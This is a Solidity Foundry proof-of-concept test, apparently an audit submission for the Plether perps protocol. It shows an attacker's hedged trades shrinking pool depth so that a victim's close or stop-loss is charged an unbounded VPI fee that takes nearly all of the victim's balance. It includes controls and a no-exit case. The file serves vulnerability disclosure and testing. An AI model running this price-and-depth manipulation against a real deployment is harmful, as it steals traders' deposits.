// SPDX-License-Identifier: AGPL-3.0
// Plether perps @ a82d4fe: close VPI k(S1^2-S0^2)/(2D) is unbounded for small D > 0; CloseAccountingLib.sol:107
// exempts only D == 0. Release risk params. Path 1.00 -> 0.50 -> 1.60, all via Router/ProtectionBook: an own hedged
// pair fills the gate, both legs are paid, D ends < 200 USDG. Victim: healthy minority LONG, 300 lots, 35k pledge, 50k
// idle. Mocks: MockPyth, USDG.
// Install: packages/perps/test/perps/nyko-vpi-sweep/
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes as T} from "@plether/perps/CfdTypes.sol";
import {OrderRouter as R} from "@plether/perps/OrderRouter.sol";
import {OrderV3Types as O} from "@plether/perps/OrderV3Types.sol";
import {IPositionProtectionActions as PA} from "@plether/perps/interfaces/IPositionProtectionActions.sol";
import {PositionProtectionTypes as P} from "@plether/perps/interfaces/PositionProtectionTypes.sol";
import {MockPyth as M} from "@plether/test-utils/MockPyth.sol";
import {Vm} from "forge-std/Vm.sol";

contract PocTest is BasePerpTest {
  uint256 constant MAX = type(uint256).max;
  uint256 constant P2 = 1.6e8;
  uint256 constant VL = 300; // victim lots (48k notional at 1.60)
  address constant A1 = address(0xA1); // attacker: A1 LONG leg, A2 SHORT leg (sizes D)
  address constant A2 = address(0xA2);
  address constant V = address(0x71C7); // victim; K = any keeper
  address constant K = address(0x4EE9);
  T.Side constant L = T.Side.LONG;
  T.Side constant S = T.Side.SHORT;
  PA book;
  uint256 pubT;
  function _riskParams() internal pure override returns (T.RiskParams memory) {
    return T.RiskParams(0.01e18, 0.4e18, 10, 20, 300, 500, 1e6, 10, 5000, 0);
  }
  function setUp() public override {
    super.setUp();
    baseMockPyth.setSynchronizeLegacyUniquePrices(false);
    book = PA(router.positionProtectionBook());
    _fundTrader(V, 85_005e6);
    _fundTrader(A1, 4e11);
    _fundTrader(A2, 9e12);
    _mark(1e8);
  }
  function _pay(uint256 p) internal returns (bytes[] memory d) {
    vm.warp(vm.getBlockTimestamp() + 1);
    vm.roll(vm.getBlockNumber() + 1);
    uint256 t = vm.getBlockTimestamp();
    M.FeedUpdate[] memory u = new M.FeedUpdate[](2);
    for (uint256 i; i < 2; ++i) u[i] = M.FeedUpdate(bytes32(i + 1), M.MockPrice(int64(int256(p)), 0, -8, t, pubT));
    (pubT, d) = (t, new bytes[](1));
    d[0] = abi.encode(u);
  }
  function _mark(uint256 p) internal {
    bytes[] memory d = _pay(p);
    vm.prank(K);
    R(address(router)).updateMarkPrice(d);
  }
  function _req(bool cl, T.Side s, uint256 lots, uint256 m) internal view returns (O.OrderRequest memory r) {
    (r.clientOrderId, r.side, r.sizeDelta, r.marginDelta, r.isClose) =
      (keccak256(abi.encode(router.nextCommitId())), s, lots * T.SIZE_QUANTUM, m, cl);
    r.targetPrice = (s == L) != cl ? 1 : CAP_PRICE;
    O.ExecutionBounds memory b = r.bounds;
    (b.submitBy, b.executionWindowSeconds, b.allowedExecutionModes) = (uint64(vm.getBlockTimestamp() + 60), 60, 7);
    b.expectedConfigHash = router.lifecycleBook().currentExecutionConfigHash();
    (b.maxExecutionBountyAssets, b.maxExecutionNotionalAssets, b.maxGrossAccountDebitAssets) = (MAX, MAX, MAX);
    (b.maxActionChargeAssets, b.maxExplicitFeesAssets, b.maxPostPositionSize) = (MAX, MAX, MAX);
    b.maxPostLeverageBps = type(uint32).max;
  }
  function _exec(uint64 id, uint256 p) internal returns (O.ExecutionResult memory) {
    bytes[] memory d = _pay(p);
    vm.prank(K);
    return R(address(router)).executeOrder(id, d);
  }

  // a commits; K executes at p
  function _trade(address a, bool cl, T.Side s, uint256 lots, uint256 m, uint256 p) internal returns (bool) {
    (O.OrderRequest memory r, uint256 s0) = (_req(cl, s, lots, m), _size(a));
    vm.prank(a);
    try R(address(router)).commitOrder(r) returns (uint64 id) {
      return _exec(id, p).status == O.LifecycleStatus.Executed && _size(a) != s0;
    } catch {
      return false;
    }
  }
  function _size(address a) internal view returns (uint256 s) {
    (s,,,,,,) = engine.positions(a);
  }
  function _D() internal view returns (uint256) {
    (uint256 a, uint256 c) = (pool.totalAssets(), engine.totalTraderClaimBalanceAssets());
    return a > c ? a - c : 0;
  }
  function _val() internal view returns (uint256) {
    return clearinghouse.balanceAssets(V);
  }

  // V opens (stop-loss 1.55 if slCharge > 0); the pair fills the gate; both legs paid
  function _book(uint256 slCharge) internal returns (uint64 pid) {
    require(_trade(V, false, L, VL, 35_000e6, 1e8));
    if (slCharge != 0) {
      _mark(1e8);
      P.PositionProtectionParams memory pp;
      (pp.stopLossTriggerPrice, pp.closeLimits) = (1.55e8, P.CloseFinancialLimits(MAX, MAX, slCharge, MAX));
      vm.prank(V);
      pid = book.createPositionProtection(pp);
    }
    require(_trade(A2, false, S, VL, VL * 0.6e8, 1e8)); // 60 % margin
    uint256 nL;
    for (uint256 st = 2000; st >= 5;) {
      if (_trade(A1, false, L, st, st * 1e6 + 1e6, 1e8)) {
        nL += st;
        require(_trade(A2, false, S, st, st * 0.6e8, 1e8));
      } else {
        st /= 2;
      }
    }
    require(_trade(A1, true, L, nL, 0, 0.5e8)); // degraded mode latches
    _mark(P2);
    uint256 d0 = _D();
    uint256 a = (d0 - 30_000e6) / 60e6; // 60 USDG per lot
    require(_trade(A2, true, S, a, 0, P2));
    require(_trade(A2, true, S, (_D() - 50e6) / ((d0 - _D()) / a + 1), 0, P2));
    assertEq(engine.totalTraderClaimBalanceAssets(), 0);
  }
  function _report(string memory tag, uint256 v0, uint256 d0) internal returns (uint256 x, uint256 y) {
    Vm.Log[] memory l = vm.getRecordedLogs();
    for (uint256 i; i < l.length; ++i) {
      bytes32 sig = keccak256("ActionChargeSettled(address,uint256,uint256,uint256)");
      if (l[i].topics.length > 1 && l[i].topics[0] == sig && l[i].topics[1] == bytes32(uint256(uint160(V)))) {
        (x, y) = abi.decode(l[i].data, (uint256, uint256));
      }
    }
    emit log(tag);
    _l(" V notional", VL * P2);
    _l(" D", d0);
    _l(" V before", v0);
    _l(" V after", _val());
    _l(" assessed", x);
    _l(" collected", y);
  }
  function _l(string memory k, uint256 v) internal {
    emit log_named_decimal_uint(k, v, 6);
  }
  function _closeV(string memory tag) internal returns (uint256 x) {
    (uint256 v0, uint256 d0) = (_val(), _D());
    vm.recordLogs();
    require(_trade(V, true, L, VL, 0, P2));
    (x,) = _report(tag, v0, d0);
  }
  function test_unbounded_close_vpi_charge_at_small_pool_depth_a_OwnCloseSwept() public {
    _book(0);
    assertGt(_closeV("(a) own full close, D tuned"), VL * P2);
    assertLt(_val(), 1e6);
  }
  function test_unbounded_close_vpi_charge_at_small_pool_depth_b_ControlZeroDepth() public {
    _book(0);
    require(_trade(A2, true, S, 7, 0, P2)); // payout > D: a claim, D == 0
    assertEq(_D(), 0);
    assertLt(_closeV("(b) control, D == 0"), 50e6);
    assertGt(_val(), 60_000e6);
  }
  function test_unbounded_close_vpi_charge_at_small_pool_depth_c_ControlRecapitalized() public {
    _book(0);
    uint256 cap = 200_000e6;
    settlementToken.mint(address(this), cap);
    settlementToken.approve(address(engine), cap);
    engine.recapitalizePool(cap);
    assertLt(_closeV("(c) control, owner recap 200k"), 1000e6);
    assertGt(_val(), 60_000e6);
  }
  function _trigger(uint64 pid) internal returns (O.ExecutionResult memory) {
    bytes[] memory d = _pay(P2);
    vm.prank(K);
    return _exec(book.triggerPositionProtection(pid, d), P2);
  }
  function test_unbounded_close_vpi_charge_at_small_pool_depth_d_KeeperStopLossSwept() public {
    uint64 pid = _book(MAX);
    (uint256 v0, uint256 d0) = (_val(), _D());
    vm.recordLogs();
    assertEq(uint8(_trigger(pid).status), uint8(O.LifecycleStatus.Executed));
    (uint256 x,) = _report("(d) keeper fires V's stop-loss", v0, d0);
    assertGt(x, VL * P2);
    assertLt(_val(), 1e6);
  }
  function _fails(address to, bytes memory cd, string memory err) internal {
    vm.prank(V);
    (bool ok, bytes memory r) = to.call(cd);
    assertFalse(ok);
    assertEq(bytes4(r), bytes4(keccak256(bytes(err))));
  }
  function test_unbounded_close_vpi_charge_at_small_pool_depth_e_FiniteLimitNoExit() public {
    uint64 pid = _book(1000e6);
    assertEq(uint8(_trigger(pid).terminalReason), uint8(O.TerminalReason.ConstraintViolation));
    vm.warp(vm.getBlockTimestamp() + 25 hours);
    _mark(P2);
    (uint256 v0, uint256 d0) = (_val(), _D());
    vm.recordLogs();
    _fails(address(book), abi.encodeCall(PA.cancelPositionProtection, (pid)), "OrderRouter__ProtectionNotArmed()");
    O.OrderRequest memory r = _req(true, L, VL, 0);
    _fails(address(router), abi.encodeCall(R.commitOrder, (r)), "OrderRouter__ProtectionActive()");
    bytes memory w = abi.encodeWithSignature("withdraw(address,uint256)", V, 1e6);
    _fails(address(clearinghouse), w, "CfdEngine__DegradedMode()");
    bytes[] memory d = _pay(P2);
    _fails(address(router), abi.encodeCall(R.executeLiquidation, (V, d)), "CfdEngine__PositionIsSolvent()");
    _report("(e) finite limit, t0+25h, no exit", v0, d0);
    emit log_named_decimal_int(" lens VPI", engineLens.previewClose(V, VL * T.SIZE_QUANTUM, P2).vpiDeltaAssets, 6);
  }
}
